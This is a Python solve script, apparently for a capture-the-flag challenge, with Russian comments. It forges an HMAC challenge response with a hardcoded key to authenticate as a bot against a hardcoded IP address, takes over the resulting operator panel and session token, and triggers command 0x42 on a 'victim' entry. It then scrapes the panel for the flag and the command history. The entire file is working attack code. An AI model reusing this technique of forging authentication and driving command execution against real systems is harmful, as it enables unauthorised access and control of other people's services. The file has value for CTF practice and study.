#!/usr/bin/env python3
"""После execute 0x42 читаем карточку истории результатов."""
import hashlib, hmac, json, re, subprocess, time, html
C = 'http://89.108.116.126:8104'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'
KEY = bytes.fromhex('584453851f29430a4b3310a1287c59549e37d4ceb305a50b685515d2ef62bc10')
FLAG = re.compile(r'CTF365\{[^}]{1,200}\}')

def req(method, path, obj=None, form=None, token=None):
    cmd = ['curl', '-sS', '-m', '20', '-A', UA, '-X', method, C + path, '-H', 'Accept: application/json,*/*']
    if token: cmd += ['-H', 'Authorization: Bearer ' + token]
    if obj is not None: cmd += ['-H', 'Content-Type: application/json', '-d', json.dumps(obj)]
    if form is not None: cmd += ['-H', 'Content-Type: application/x-www-form-urlencoded', '--data', form]
    return subprocess.run(cmd, capture_output=True, text=True).stdout

reg = json.loads(req('POST', '/api/register', {'bot_id': 'tb01'}))
ch = reg['challenge']
auth = json.loads(req('POST', '/api/auth', {'bot_id': 'tb01', 'challenge': ch,
                  'response': hmac.new(KEY, bytes.fromhex(ch), hashlib.sha256).hexdigest()}))
panel, tok = auth['operator_panel'], auth['session_token']
req('POST', panel + '/victim/tb01/execute', form='cmd_id=0x42')
time.sleep(1.0)
d = req('GET', panel + '/victim/tb01', token=tok)
open('/tmp/panel2.html', 'w', encoding='utf-8').write(d)
print('длина панели:', len(d))
for m in FLAG.finditer(d):
    print('!!! ФЛАГ:', m.group(0))
i = d.find('История и результаты')
seg = d[i:i+8000]
t = re.sub(r'\s+', ' ', html.unescape(re.sub(r'<[^>]+>', ' ', seg)))
print('\n════ карточка истории ════')
print(t[:2500])
